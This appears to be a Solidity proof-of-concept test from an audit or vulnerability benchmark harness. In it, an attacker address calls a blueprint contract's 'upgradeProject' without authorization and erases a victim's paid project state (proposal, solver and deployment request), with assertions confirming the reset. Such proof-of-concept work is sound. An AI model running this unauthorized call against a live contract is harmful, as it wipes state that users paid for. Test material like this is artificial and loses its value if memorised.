// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_490_L11_r1 is ExhibitHarness {
    address internal user = address(0xB0B);
    address internal attacker = address(0xBAD);

    function _setupPaidProject() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(user, 200e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(user);
        blueprint.userTopUp(address(mockToken), 50e18);

        vm.prank(user);
        blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            address(0),
            "serverURL",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(user);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPaidProject();

        (address solverBefore, bytes32 proposalBefore, bytes32[] memory depsBefore) =
            blueprint.getProjectInfo(projectId);
        assertTrue(proposalBefore != bytes32(0) || depsBefore.length > 0, "no paid project state");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projectId);
        bool ok = _bypass("unauthorizedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject bypass failed");

        (address solverAfter, bytes32 proposalAfter, bytes32[] memory depsAfter) =
            blueprint.getProjectInfo(projectId);
        assertEq(proposalAfter, bytes32(0), "proposal not reset");
        assertEq(solverAfter, address(0), "solver not reset");
        assertEq(depsAfter.length, 0, "deployment request not reset");
    }
}
